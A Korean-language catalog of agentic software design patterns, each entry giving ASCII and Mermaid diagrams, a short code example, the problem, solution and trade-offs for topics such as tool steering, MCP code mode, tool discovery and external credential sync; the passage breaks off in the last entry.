### When to use

- 개발자 도구 구축 시
- 슬래시 커맨드 생성 시
- 에이전트 지원 워크플로우 설계 시

### Trade-offs: Pros

- 유지보수 감소 (단일 구현)
- 양쪽 모두 일관된 동작
- 단일 테스트 스위트

### Trade-offs: Cons

- 양쪽 에르고노믹스 만족 필요
- 최적화 타협 가능성
- 문서화 과제

---

## LLM-Friendly API Design

`llm-friendly-api-design` · [View Original →](https://agentic-patterns.com/patterns/llm-friendly-api-design/)

### Flow (ASCII)

```text
Human API          LLM-Friendly API
─────────          ────────────────
Complex nesting    Flat structure
Implicit version   Explicit v2.0
Cryptic errors     Actionable errors
Many indirects     2 levels max
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[API v2.0] --> B[Self-descriptive]
          B --> C[Clear Errors]
          C --> D[LLM Success]
```

### Example

```python
# LLM-friendly function
def create_user_v2(
    name: str,      # Descriptive param names
    email: str
) -> UserResult:   # Typed return
    """Creates a new user account."""
    # Clear errors, not cryptic codes
```

### Problem

인간용으로 설계된 API는 LLM에게 종종 모호하거나 복잡하여 도구 사용 신뢰성 저하

### Solution

명시적 버저닝, 자기 설명적 이름, 명확한 에러, 최소 간접 참조로 API 설계

### When to use

- 에이전트 호출 가능 API 구축
- LLM에 도구 노출
- 내부 라이브러리 설계

### Trade-offs: Pros

- 안정적인 LLM 도구 사용
- 자기 수정 에러

### Trade-offs: Cons

- API 재설계 노력
- 장황해질 수 있음

---

## Multi-Platform Communication Aggregation

`multi-platform-communication-aggregation` · [View Original →](https://agentic-patterns.com/patterns/multi-platform-communication-aggregation/)

### Flow (ASCII)

```text
                    ┌─── iMessage ───┐
                    │                │
Query ──▶ Agent ───┼─── Slack ──────┼──▶ Aggregate ──▶ Results
                    │                │
                    └─── Email ──────┘

Output: [{platform, sender, time, content, url}, ...]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          Q[User Query] --> A[Aggregator]
          A --> M[iMessage]
          A --> S[Slack]
          A --> E[Email]
          M --> R[Results]
          S --> R
          E --> R
          R --> T[Unified Table]
```

### Example

```bash
search_all() {
  query="$1"
  messages search "$query" > /tmp/msg.json &
  slack search "$query" > /tmp/slack.json &
  email search "$query" > /tmp/email.json &
  wait
  aggregate_results /tmp/*.json
}
```

### Problem

여러 플랫폼(이메일, Slack, iMessage 등)에 분산된 커뮤니케이션에서 정보를 찾으려면 각각 수동 검색이 필요함

### Solution

모든 플랫폼을 병렬로 검색하고 결과를 통합된 포맷으로 집계하는 단일 인터페이스 제공

### When to use

- "어디서 X가 Y 언급했지?" 검색
- 플랫폼을 기억 못하는 대화 찾기
- 크로스 플랫폼 감사/컴플라이언스
- 통합 인박스 구축

### Trade-offs: Pros

- 한 번의 쿼리로 전체 검색
- 병렬 실행으로 지연 최소화
- 새 플랫폼 확장 용이

### Trade-offs: Cons

- 플랫폼별 어댑터 유지 필요
- 플랫폼 간 랭킹 기준 모호
- 개인정보 노출 위험 증가

---

## Patch Steering via Prompted Tool Selection

`patch-steering-via-prompted-tool-selection` · [View Original →](https://agentic-patterns.com/patterns/patch-steering-via-prompted-tool-selection/)

### Flow (ASCII)

```text
User: "Refactor X" ──▶ [+Prompt: "Use ASTRefactor"] ──▶ Agent
                                                          │
                                                    Selects: ASTRefactor
                                                          │
                                                          ▼
                                                    Safe AST Patch
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[User Request] --> B[Augmented Prompt]
          B --> C[Agent selects ASTRefactor]
          C --> D[Safe Code Patch]
```

### Example

```python
# Prompt template with tool steering
prompt = f"""
Task: {task_description}
Preferred tool: ASTRefactor
Usage: {{"file": str, "pattern": str}}
Fallback: apply_patch if AST fails
"""
```

### Problem

여러 패칭 도구를 가진 에이전트가 최적이 아닌 도구를 선택하여 일관성 없고 낮은 품질의 결과 초래

### Solution

명시적인 자연어 지시로 도구 선택 유도, 프롬프트에서 선호 도구와 사용 패턴을 지정

### When to use

- 여러 패칭/리팩토링 도구가 있는 경우
- 일관된 도구 사용이 필요할 때
- 텍스트 치환보다 AST 안전 작업 선호 시

### Trade-offs: Pros

- 예측 가능한 도구 선택 동작
- 시맨틱 도구로 높은 코드 품질

### Trade-offs: Cons

- 프롬프트 길이 증가
- 도구 진화에 따른 유지보수 필요

---

## Shell Command Contextualization

`shell-command-contextualization` · [View Original →](https://agentic-patterns.com/patterns/shell-command-contextualization/)

### Flow (ASCII)

```text
User ──▶ "!ls -la" ──▶ Interface ──▶ Shell ──▶ Output
                                        │
          Agent Context ◀───────────────┘
              [cmd + output injected]
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          User->>Interface: !ls -la
          Interface->>Shell: Execute command
          Shell-->>Interface: Output
          Interface->>Agent: Inject cmd + output
          Agent-->>User: Response with context
```

### Example

```bash
# User types in Claude Code:
!git status

# Agent receives in context:
# Command: git status
# Output: On branch main, 2 files changed...
```

### Problem

셸 명령 출력을 에이전트 컨텍스트에 수동으로 복사하는 것은 번거롭고 오류가 발생하기 쉬움

### Solution

셸 명령을 실행하고 명령과 출력을 모두 에이전트 컨텍스트에 자동 주입하는 특수 접두사(예: !) 제공

### When to use

- 에이전트가 실시간 환경 상태를 필요로 할 때
- git 상태, 파일 목록, 테스트 결과 확인 시
- 에이전트 지원을 받으며 대화형 디버깅할 때

### Trade-offs: Pros

- 원활한 환경 통합
- 수동 복사-붙여넣기 불필요

### Trade-offs: Cons

- 임의 명령으로 인한 보안 위험
- 큰 출력이 컨텍스트를 비대하게 만들 수 있음

---

## Tool Use Steering via Prompting

`tool-use-steering-via-prompting` · [View Original →](https://agentic-patterns.com/patterns/tool-use-steering-via-prompting/)

### Flow (ASCII)

```text
User Task ──┬──▶ [Direct: "Use file search tool"]
            │
            ├──▶ [Teach: "Use barley CLI, -h for help"]
            │
            ├──▶ [Implicit: "commit, push, pr"]
            │
            └──▶ [Think: "*think hard*"]
                       │
                       ▼
               Agent Tool Selection ──▶ Execute
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[User Task] --> B[Available Tools]
          A --> C[Explicit Guidance]
          C --> D[Direct Invocation]
          C --> E[Teaching Usage]
          C --> F[Implicit Shortcut]
          D & E & F --> G[Agent Selection]
          G --> H[Execute]
```

### Example

```text
# Direct invocation
"Use the file search tool to find config files"

# Teaching tool usage
"Use our barley CLI to check logs. -h for help"

# Implicit shortcut (learned association)
"commit, push, pr"  # agent knows git workflow
```

### Problem

도구가 있다고 해서 에이전트가 적절하게 사용하는 것은 아님, 특히 커스텀이나 팀 전용 도구의 경우

### Solution

명시적 프롬프트로 도구 선택 가이드: 직접 호출, 도구 사용법 교육, 암묵적 단축어, 심층 추론 트리거

### When to use

- 커스텀 또는 팀 전용 도구 존재
- 에이전트 도구 선택이 최적이 아님
- 새 도구 워크플로우 교육

### Trade-offs: Pros

- 도구 사용에 대한 직접 제어
- 커스텀 도구 온보딩 가능

### Trade-offs: Cons

- 프롬프트 엔지니어링 필요
- 에이전트 자율성 감소 가능

---

## Agent SDK for Programmatic Control

`agent-sdk-for-programmatic-control` · [View Original →](https://agentic-patterns.com/patterns/agent-sdk-for-programmatic-control/)

### Flow (ASCII)

```text
Application/Script ──▶ Agent SDK
                            │
          ┌─────────────────┼─────────────────┐
          │                 │                 │
          ▼                 ▼                 ▼
     CLI Interface    Python Lib      TS Library
          │                 │                 │
          └─────────────────┼─────────────────┘
                            ▼
                       Agent Core
                     (Tools, Memory)
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Application/Script] --> B[Agent SDK]
          B --> C[CLI Interface]
          B --> D[Python Library]
          B --> E[TypeScript Library]
          C & D & E --> F[Agent Core]
          F --> G[Tool Access]
          F --> H[Memory]
```

### Example

```bash
# CLI usage for CI/CD
$ claude -p "what changed this week?" \
  --allowedTools "Bash(git log:*)" \
  --output-format json

# Python SDK
agent.run("Review PR", tools=["git"])
```

### Problem

대화형 인터페이스는 CI/CD 파이프라인, 스케줄 작업, 커스텀 애플리케이션 통합을 지원하지 않음

### Solution

프로그래밍 방식 접근 및 자동화를 위해 에이전트 액션을 노출하는 SDK(CLI, Python, TypeScript) 제공

### When to use

- CI/CD 통합이 필요할 때
- 커스텀 애플리케이션 구축 시
- 배치 처리 워크플로우

### Trade-offs: Pros

- 자동화 파이프라인 가능
- 유연한 통합 옵션

### Trade-offs: Cons

- SDK 학습 곡선
- API 키 관리가 필요할 수 있음

---

## Code Mode MCP Tool Interface

`code-first-tool-interface-pattern` · [View Original →](https://agentic-patterns.com/patterns/code-first-tool-interface-pattern/)

### Flow (ASCII)

```text
Traditional:
  LLM ──▶ Tool1 ──▶ [JSON 1000t] ──▶ LLM
  LLM ──▶ Tool2 ──▶ [JSON 1000t] ──▶ LLM
  LLM ──▶ Tool3 ──▶ [JSON 1000t] ──▶ LLM

Code Mode:
  LLM ──▶ V8 Isolate ┬──▶ Tool1
                     ├──▶ Tool2
                     └──▶ Tool3
                          │
                     [Condensed] ──▶ LLM
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[LLM] -->|TypeScript| B[V8 Isolate]
          B -->|binding| C[MCP Server]
          C --> D[APIs]
          D --> C
          C --> B
          B -->|condensed| A
```

### Example

```typescript
// LLM generates orchestration code
const vpc = await createVPC({name: "demo"})
const igw = await createInternetGateway(vpc.id)
const sg = await createSecurityGroup(vpc.id, rules)
const ec2 = await launchEC2({vpcId: vpc.id})
// All calls in isolate - only result to LLM
return {vpcId: vpc.id, publicIP: ec2.ip}
```

### Problem

전통적인 MCP 도구 호출이 모든 중간 JSON을 컨텍스트로 통과시켜, 다단계 및 팬아웃 작업에서 막대한 토큰 낭비 발생

### Solution

LLM이 V8 아이솔레이트에서 MCP 도구를 오케스트레이션하는 TypeScript 코드 작성; 최종 결과만 컨텍스트로 반환

### When to use

- 명확한 시퀀스의 다단계 워크플로우
- 팬아웃 작업 (100개 이상 항목 처리)
- 토큰 비용이나 지연시간이 중요할 때

### Trade-offs: Pros

- 다단계 워크플로우에서 10배 이상 토큰 감소
- 루프로 극적인 팬아웃 효율성
- 오류 처리와 재시도로 자가 디버깅

### Trade-offs: Cons

- V8 아이솔레이트 인프라 필요
- 동적 탐색 루프에 부적합
- 중간에 지능이 필요하면 목적에 어긋남

---

## Dynamic Code Injection

`dynamic-code-injection-on-demand-file-fetch` · [View Original →](https://agentic-patterns.com/patterns/dynamic-code-injection-on-demand-file-fetch/)

### Flow (ASCII)

```text
User: "@src/Button.js"
         │
         ▼
┌─────────────────────────────┐
│  Preprocessor               │
│  1. Parse @mention          │
│  2. Read file (lines 1-50)  │
│  3. Inject into context     │
└─────────────────────────────┘
         │
         ▼
Agent: [Context + Button.js] ──▶ Continue
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant U as User
          participant P as Preprocessor
          participant FS as File System
          participant A as Agent
          U->>P: @src/Button.js:10-50
          P->>FS: Read lines 10-50
          FS-->>P: File content
          P->>A: Inject into context
          A-->>U: Continue with file visible
```

### Example

```python
# Syntax examples
"@path/to/file.ext"        # Full file
"/load file.ext:10-50"     # Line range
"/summarize test_spec.py"  # Extract summary

# Injected as:
# /// BEGIN Button.js
# ...content...
# /// END Button.js
```

### Problem

파일을 수동으로 프롬프트에 복사하는 것은 지루하고 토큰을 낭비하며 워크플로우 흐름을 방해한다.

### Solution

@filename 또는 /load 구문으로 온디맨드 파일 주입 허용, 파일을 가져와 선택적으로 요약하고 컨텍스트에 삽입.

### When to use

- 인터랙티브 코딩 세션
- 익숙하지 않은 코드베이스 탐색
- 대화 중 특정 파일 컨텍스트 필요

### Trade-offs: Pros

- 인터랙티브 코드 탐색
- 수동 복사/붙여넣기 불필요
- 에이전트 정확도 향상

### Trade-offs: Cons

- 파일 시스템 접근 필요
- 샌드박스 미적용 시 보안 위험
- 요약 시 컨텍스트 손실 가능

---

## Progressive Tool Discovery

`progressive-tool-discovery` · [View Original →](https://agentic-patterns.com/patterns/progressive-tool-discovery/)

### Flow (ASCII)

```text
servers/
├── google-drive/   ──▶ list (names only)
│   ├── getDocument     ──▶ search (+ description)
│   └── listFiles           ──▶ get (full schema)
├── slack/
└── github/

Agent: list_dir("./servers/") → ["google-drive/", ...]
       search_tools("google-drive/*", "name+desc")
       get_tool_definition("getDocument") → {schema}
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[List Servers] --> B[Browse Category]
          B --> C[Search Tools]
          C --> D[Get Full Schema]
          D --> E[Execute Tool]
```

### Example

```python
# Progressive discovery workflow
servers = list_directory("./servers/")  # names only
tools = search_tools("google-drive/*",
                     detail="name+description")
schema = get_tool_definition(
    "servers/google-drive/getDocument"
)  # full JSON schema when needed
```

### Problem

대규모 도구 카탈로그에서 모든 도구 정의를 사전 로드하면 과도한 컨텍스트 윈도우 공간을 소비하여 실제 작업 실행 공간이 제한됨.

### Solution

파일시스템 계층 구조로 도구를 제공하여 에이전트가 온디맨드로 기능을 탐색하고, 필요에 따라 다른 상세 수준(이름만, 설명, 전체 스키마) 요청.

### When to use

- 20개 이상 도구가 있는 시스템
- MCP 서버 구현
- 다양한 기능의 플러그인 아키텍처

### Trade-offs: Pros

- 초기 컨텍스트 소비 감소
- 수백 개 도구로 확장 가능
- 자연스러운 파일시스템 탐색

### Trade-offs: Cons

- 탐색 오버헤드 추가
- 도구 찾기에 여러 라운드트립
- 신중한 조직화 필요

---

## Subagent Compilation Checker

`subagent-compilation-checker` · [View Original →](https://agentic-patterns.com/patterns/subagent-compilation-checker/)

### Flow (ASCII)

```text
Main ──▶ "Compile svc-A" ──▶ CompileSubagent ──▶ Build
                                                  │
         Main Context ◀───────────────────────────┘
           [{file:"x.go", line:10, err:"..."}]
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Main->>Subagent: Compile module A
          Subagent->>Build: go build
          alt Success
              Subagent-->>Main: {status: ok, artifact: "a.bin"}
          else Failure
              Subagent-->>Main: [{file, line, error}]
          end
```

### Example

```python
result = spawn_compile_agent("auth-service")
# Returns concise error summary:
# [{file:"auth.go", line:85, error:"undefined"}]
main_context.inject(result.errors)
```

### Problem

전체 빌드 로그를 메인 에이전트 컨텍스트에 포함하면 컨텍스트 길이가 폭발하고 추론이 느려짐

### Solution

각 모듈을 컴파일하는 전문 서브에이전트를 생성하고, 간결한 오류 요약만 메인 에이전트에 반환

### When to use

- 다중 모듈/마이크로서비스 프로젝트
- 빌드 로그가 컨텍스트에 비해 너무 장황할 때
- 병렬 컴파일이 필요할 때

### Trade-offs: Pros

- 메인 에이전트 컨텍스트가 깔끔하게 유지됨
- 병렬 빌드 가능

### Trade-offs: Cons

- 서브에이전트 관리 인프라 필요
- 빌드 의존성 조율

---

## Virtual Machine Operator Agent

`virtual-machine-operator-agent` · [View Original →](https://agentic-patterns.com/patterns/virtual-machine-operator-agent/)

### Flow (ASCII)

```text
User ──▶ Agent ──▶ ┌──────────────────────┐
                   │    VIRTUAL MACHINE   │
                   │ ┌──────────────────┐ │
                   │ │ Execute Code     │ │
                   │ │ Install Packages │ │
                   │ │ File Operations  │ │
                   │ │ Run Applications │ │
                   │ └──────────────────┘ │
                   └──────────┬───────────┘
                              │
                   Agent ◀────┘ Results
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          User->>Agent: Complex Task
          Agent->>VM: Execute Code
          Agent->>VM: Install Packages
          Agent->>VM: File Ops
          VM-->>Agent: Results
          Agent-->>User: Task Report
```

### Example

```python
# Agent operating in VM environment
vm.execute("pip install pandas matplotlib")
vm.execute("python analyze_data.py")
vm.read_file("/output/report.pdf")
vm.execute("git add . && git commit -m 'Add report'")
# Agent has full computer operator capability
```

### Problem

코드 생성에 제한된 에이전트는 전체 컴퓨터 환경 상호작용이 필요한 복잡한 작업을 수행할 수 없음

### Solution

에이전트에게 전용 VM 환경 접근 권한을 부여하여 코드 실행, 패키지 설치, 파일 관리, 애플리케이션 실행 가능하게 함

### When to use

- 작업이 전체 OS 상호작용 필요
- 소프트웨어 설치 및 실행 필요
- 복잡한 다단계 시스템 작업

### Trade-offs: Pros

- 범용 디지털 오퍼레이터
- 전체 시스템 기능

### Trade-offs: Cons

- 높은 보안 위험
- 리소스 집약적

---

## Agentic Search Over Vector Embeddings

`agentic-search-over-vector-embeddings` · [View Original →](https://agentic-patterns.com/patterns/agentic-search-over-vector-embeddings/)

### Flow (ASCII)

```text
Traditional RAG:
  Code ──▶ Index ──▶ Vector DB ──▶ Query
           (stale)     (infra)

Agentic Search:
  Query ──▶ grep/find ──▶ Refine ──▶ Results
              │              │
              └──────────────┘
           (current state, no infra)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Search Query] --> B[grep/ripgrep]
          B --> C[Analyze Results]
          C --> D{Found?}
          D -->|No| E[Refine Search]
          E --> B
          D -->|Yes| F[Return Results]
```

### Example

```python
# Instead of vector search:
# vector_db.index(codebase)  # stale!
# results = vector_db.query(embed(q))

# Use agentic search:
agent.call_tool("grep", "function.*auth")
agent.call_tool("find", "**/auth/*.ts")
agent.refine_search_based_on_results()
```

### Problem

벡터 임베딩은 지속적인 재인덱싱, 로컬 변경 처리, 인프라 오버헤드가 필요함

### Solution

벡터 검색을 bash, grep, 파일 탐색을 사용하는 에이전틱 검색으로 대체 - 사전 인덱싱 불필요

### When to use

- 자주 변경되는 코드베이스
- 벡터 인프라가 없을 때
- 보안에 민감한 배포

### Trade-offs: Pros

- 인덱싱 유지보수 불필요
- 항상 현재 상태를 검색

### Trade-offs: Cons

- 여러 번 반복이 필요할 수 있음
- 매우 큰 코드베이스에서 느림

---

## Code-Over-API Pattern

`code-over-api-pattern` · [View Original →](https://agentic-patterns.com/patterns/code-over-api-pattern/)

### Flow (ASCII)

```text
Direct API (High Cost):
  Agent ──▶ API ──▶ [10K rows: 150K tokens] ──▶ Context

Code-Over-API (Low Cost):
  Agent ──▶ Write Code ──▶ Sandbox
                              │
                         [Process 10K]
                              │
                         [Filter/Agg]
                              │
                         [Summary: 2K] ──▶ Context
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent] -->|write code| B[Sandbox]
          B -->|fetch| C[API/Data]
          C -->|10K rows| B
          B -->|process| B
          B -->|summary only| A
```

### Example

```python
def process_spreadsheet():
    # Fetch in execution env (not context)
    rows = spreadsheet.getRows(sheet_id="abc")
    # Filter in code
    active = [r for r in rows if r.status == "active"]
    # Only summary to context
    print(f"Found {len(active)} of {len(rows)}")
    return active[:5]  # Sample only
```

### Problem

직접 API 호출이 모든 중간 데이터를 모델의 컨텍스트 윈도우로 통과시켜, 데이터 집약적 워크플로우에서 15만+ 토큰 소비

### Solution

에이전트가 샌드박스에서 실행되는 코드 작성; 데이터 처리는 실행 환경에서 발생하고 결과만 컨텍스트로 반환

### When to use

- 데이터 집약적 워크플로우 (스프레드시트, 데이터베이스, 로그)
- 다단계 변환 또는 집계
- 토큰 사용량이 중요한 비용 민감 애플리케이션

### Trade-offs: Pros

- 극적인 토큰 감소 (15만에서 2천으로 보고됨)
- 낮은 지연시간 (컨텍스트 API 호출 감소)
- 데이터 처리 작업에 자연스러운 적합성

### Trade-offs: Cons

- 보안 코드 실행 인프라 필요
- 에이전트가 올바른 코드를 작성해야 함
- 오류 디버깅이 컨텍스트가 아닌 실행 환경에서 발생

---

## Visual AI Multimodal Integration

`visual-ai-multimodal-integration` · [View Original →](https://agentic-patterns.com/patterns/visual-ai-multimodal-integration/)

### Flow (ASCII)

```text
         ┌─────────┐
Text ────┤         │
         │ Multi   ├──▶ Cross-Modal ──▶ Solution
Image ───┤ Modal   │    Reasoning
         │ Model   │
Video ───┤         │
         └─────────┘

Image ──▶ [OCR] + [Objects] + [Spatial] ──▶ Understanding
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Text Query] --> M[Multimodal LLM]
          B[Image] --> M
          C[Video] --> M
          M --> D[Object Detection]
          M --> E[OCR]
          M --> F[Spatial Understanding]
          D & E & F --> G[Combined Solution]
```

### Example

```python
class VisualAIAgent:
    async def process(self, task, image):
        analysis = await self.mm_llm.analyze(
            prompt=f"Task: {task}",
            image=image
        )
        # Extract: objects, OCR text, spatial info
        return await self.solve_with_visual(analysis)
```

### Problem

텍스트 전용 에이전트는 이미지, 비디오, 다이어그램, UI 스크린샷의 중요한 시각 정보를 놓침

### Solution

멀티모달 모델(LMM)을 통합하여 시각 입력 수용, 정보 추출, 텍스트와 결합한 교차 모달 추론 수행

### When to use

- 작업에 이미지나 스크린샷 포함
- UI 디버깅 또는 시각 분석
- 문서/차트 이해

### Trade-offs: Pros

- 새로운 시각 작업 카테고리 가능
- 더 자연스러운 보여주기 상호작용

### Trade-offs: Cons

- 높은 계산 비용
- 시각 데이터 프라이버시 우려

---

---

## Agent-First Tool Discovery

`agent-first-tool-discovery` · [View Original →](https://agentic-patterns.com/patterns/agent-first-tool-discovery/)

> MCP registry, A2A card, OpenAPI spec, 자체 디렉터리의 tool과 agent를 하나의 정규화된 검색 화면으로 색인하고, agent에 의미 있는 신호로 순위를 매김.

### Diagrams & Code

```javascript
agent_needs("calendar integration")
  → query tool_discovery_index("calendar API", filters={protocol: "mcp"})
  → receive [{name: "cal-service", url: "...", auth: "api_key", mcp_verified: true, score: 92}]
  → agent evaluates candidates by score, protocol match, auth requirements
  → agent connects to top candidate directly
```

```mermaid
graph TD
    A[MCP Registries] --> N[Schema Normalization]
    B[agents.txt Crawler] --> N
    C[A2A Agent Cards] --> N
    O[OpenAPI Specs & Directories] --> N
    N --> I[Unified Discovery Index]
    I --> P[Active Validation]
    P --> S[Agentic Scoring]
    S --> Q[Search API / MCP Server]
```

### Problem

agent와 tool discovery는 서로 참조하지 않는 여러 방식으로 흩어져 있음: MCP registry(공식 registry는 September 2025부터 preview)와 기존 third-party 디렉터리, agents.txt, A2A, OpenAPI spec과 vendor marketplace. MCP registry에 있는 agent는 A2A agent card나 agents.txt에 나오지 않고, 반대도 같음. tool 목록은 system prompt에 하드코딩되거나 사람이 문서를 찾아야 함. agent에게 없는 capability가 필요할 때, 모든 화면을 가로질러 구조화되고 검증된 결과를 주는 프로그램 검색이 없음.

### Solution

여러 registry와 protocol을 정규화하는, agent 소비자용 검색 index를 만들거나 씀. 핵심 단계: 1) registry crawling으로 각 registry의 목록을 주기적으로 수집함. 2) schema normalization으로 metadata를 공통 레코드(name, description, base URL, capabilities, transport, endpoint, protocol, authentication type)로 매핑하고 protocol tag를 붙임. 3) HTML이 아니라 구조화된 JSON을 돌려주는 REST 또는 MCP 검색 API를 제공함. 4) uptime, 문서 완성도, MCP 준수, 응답 지연, schema 가용성 같은 agent 관련 신호로 순위를 매기고, endpoint를 직접 probe해 검증함. 5) MCP JSON-RPC, REST(OpenAPI), llms.txt 등 agent가 이미 쓰는 protocol로 검색을 노출함. 이로써 '검색, 문서 읽기, 평가, 통합'이라는 사람 루프를 프로그램 query 하나로 대체함. 다만 October 2026 기준 중립적인 cross-registry 전체 구현은 확인되지 않아 제안으로 봐야 함.

### When to use

- agent가 사람 도움 없이 runtime에 새 tool을 찾고 얻어야 함
- orchestrator가 capability 일치로 작업을 tool에 보냄
- 플랫폼이 쓰는 모든 protocol을 다루는 단일 registry가 없음

### Avoid when

- tool 집합이 고정되어 있고 미리 알려져 있음
- 필요한 tool이 비공개라 어느 index에도 없음
- 정규화 과정에서 빠지는 protocol별 metadata가 필요함

### Trade-offs: Pros

- tool 선택 루프에서 사람을 완전히 뺌
- 구조화된 결과로 HTML 파싱과 web scraping의 prompt injection 위험을 없앰
- 모든 protocol에 검색 화면 하나를 제공해 protocol 변화에 적응하고 단일 registry 종속을 줄임
- 검증으로 죽었거나 규격에 안 맞는 서비스를 미리 걸러냄
- protocol-native 접근으로 MCP나 REST를 쓰는 agent에 추가 통합 작업이 없음

### Trade-offs: Cons

- crawling과 검증을 하는 index 유지와 registry별 crawler가 필요하고 운영 비용이 듦
- 집계가 직접 registry 조회보다 지연을 더하고, 동기화 주기보다 registry가 빨리 바뀌면 데이터가 오래됨
- schema normalization에서 protocol별 metadata가 빠짐
- coverage가 index 범위에 달려 있어 틈새나 비공개 tool은 빠질 수 있음
- discovery가 신뢰를 뜻하지 않음: index는 목록 정확성만 검증하고, agent는 운영자의 scoring 방식을 믿어야 함
- 의존성이 늘어 discovery 서비스가 멈추면 새 tool을 찾지 못함

### How to use it

**적합한 경우:**

- 사람의 안내 없이 런타임에 새 기능을 얻어야 하는 자율 에이전트
- 프로토콜 경계를 넘어, 기능 매칭을 기준으로 작업을 전문 도구나 에이전트로 보내는 에이전트 오케스트레이터
- 에이전트가 통합을 제안하거나 자동으로 설정하는 개발자 도구, 또는 개발자가 어느 레지스트리에 에이전트가 있는지 몰라도 IDE와 CLI가 에이전트를 보여 주는 경우

**구현 시 고려할 점:**

- 최소한 다음을 인덱싱해요: 서비스 이름, 설명, base URL, 지원 프로토콜, 인증 방법, 기계가 읽을 수 있는 capability schema
- 가능하면 임시 크롤링 대신 공식 MCP Registry API 위에 만들어요. 이 API는 이미 표준 `server.json` 메타데이터, DNS로 검증한 namespace, 클라이언트와 aggregator용 REST API를 제공해요
- 사용 사례에서 커버리지가 가장 높은 레지스트리부터 시작하고, 조금씩 넓혀요
- 전체 재크롤링 대신 레지스트리별 rate limit을 둔 증분 동기화를 써요. 정규화한 메타데이터는 각 레지스트리의 업데이트 주기에 맞춘 TTL로 캐시해요
- 능동 검증(엔드포인트 확인, MCP handshake 검증)은 수동 카탈로그보다 결과 품질을 높여요
- 도구가 쓰는 프로토콜과 같은 프로토콜로 discovery를 제공해요. MCP 서버를 인덱싱하면, discovery도 MCP 서버로 제공해요. 그러면 에이전트가 다른 에이전트를 프로그램으로 찾을 수 있어요
- 잘 알려진 URL에 `llms.txt`와 OpenAPI 스펙을 게시해요. 그러면 에이전트가 discovery 서비스를 찾을 수 있어요

**다른 패턴과의 관계:**

- [Static Service Manifest for Agents](https://static-service-manifest-for-agents.md/)를 확장해요: manifest는 서비스 하나를 설명하고, 이 패턴은 여러 서비스를 가로질러 인덱싱해요
- [Progressive Tool Discovery](https://progressive-tool-discovery.md/)를 보완해요: 이 패턴은 후보를 찾고, progressive discovery는 선택 후 런타임에 세부 정보를 불러와요

### References

- [The MCP Registry](https://modelcontextprotocol.io/registry/about) — 1차 출처예요. 공개 MCP 서버를 위한 공식 중앙 메타데이터 저장소이고, Anthropic, GitHub, Microsoft, PulseMCP가 지원해요. 클라이언트와 aggregator를 위해 `server.json` 메타데이터, namespace 검증, REST API를 제공해요(preview 단계).
- [MCP Registry repository](https://github.com/modelcontextprotocol/registry) — MCP 서버를 위한 공식 커뮤니티 주도 registry예요. 2025년 9월부터 preview 단계이고, API는 2025년 10월부터 v0.1로 고정되어 있어요.
- [Smithery](https://smithery.ai/) — 구조화된 메타데이터(설명, 도구, 인증, 가격)로 MCP 서버를 색인하는 운영 중인 registry예요. MCP Registry 문서가 설명하는 aggregator 역할의 예시예요.
- [agents.txt](https://agents-txt.com/) — agents.txt 규약이에요. 지원하는 agent 프로토콜(MCP, A2A, 결제 등)을 알리는 well-known 파일이고, 기계가 읽는 `agents.json` 짝 파일이 있어요. 이 패턴이 모으는 discovery 계층 하나를 문서화해요. 모으는 일 자체를 문서화하지는 않아요.
- [A2A Protocol](https://github.com/a2aproject/A2A) — 공개 agent-to-agent 프로토콜 저장소예요. Linux Foundation 아래의 오픈소스 프로젝트예요(Google이 기여했어요).
- [Introducing the Agents API (OpenAI, October 2026)](https://openai.com/index/introducing-the-agents-api) — 관련된 2026년 근거예요. 관리형 서비스이고, 내장 tool search가 런타임에 필요한 도구 정의를 불러와요. 이 서비스는 registry 사이의 discovery가 아니라 한 제공자 안의 정의를 관리해요.
- llms.txt 커뮤니티 명세: [https://llmstxt.org](https://llmstxt.org/)
- Model Context Protocol (MCP): [https://modelcontextprotocol.io](https://modelcontextprotocol.io/) — 프로토콜 배경 자료예요. registry 사이의 aggregation 자료는 아니에요.
- 이전 버전은 "ACDP" 명세로 [agentsprotocol.ai](http://agentsprotocol.ai/)를 링크했어요. 그 도메인이 더 이상 열리지 않아서 링크를 지웠어요.
- 커뮤니티 예시(작성자 관련): [https://nothumansearch.ai](https://nothumansearch.ai/)

---

## External Credential Sync

`external-credential-sync` · [View Original →](https://agentic-patterns.com/patterns/external-credential-sync/)

> 다른 도구의 keychain과 설정 파일에서 AI 자격 증명을 읽어 agent 저장소로 동기화함. TTL 캐시 읽기, refresh fence, 저장된 소유권 표시를 사용함.

### Diagrams & Code

```typescript
const EXTERNAL_CLI_SYNC_TTL_MS = 15 * 60 * 1000;  // 15 minutes cache

/** Provider ids whose external CLI credentials can be refreshed by this owner. */
function listExternalCliSyncProviderIds(): string[] {
  return ["minimax-portal", "minimax", "minimax-cli"];
}

/** Read a CLI credential only for safe bootstrap of an unusable local profile. */
function readExternalCliBootstrapCredential(params: {
  profileId: string;
  credential: OAuthCredential;
}): OAuthCredential | null {
  if (!isMiniMaxCliProfile(params)) return null;
  const imported = readMiniMaxCliCredentialsCached({
    ttlMs: EXTERNAL_CLI_SYNC_TTL_MS,
  });
  if (imported && isOAuthRefreshFence(params.credential)) {
    // An external snapshot has no generation ordering proof. It must not
    // clear a fence and make an older single-use refresh token replayable.
    return null;
  }
  return imported;
}
```

```typescript
const PERSISTED_EXTERNAL_CLI_AUTH_FLOW = "external-cli";

/** True when durable metadata assigns this stored profile to an external CLI owner. */
function isPersistedExternalCliAuthProfile(params: {
  profileId: string;
  credential: OAuthCredential;
}): boolean {
  if (!isMiniMaxCliProfile(params)) return false;
  // Historical native logins and CLI imports share an unmarked shape.
  // Only exact CLI token backfill may assign durable external ownership.
  return params.credential.authFlow === PERSISTED_EXTERNAL_CLI_AUTH_FLOW;
}
```

### Problem

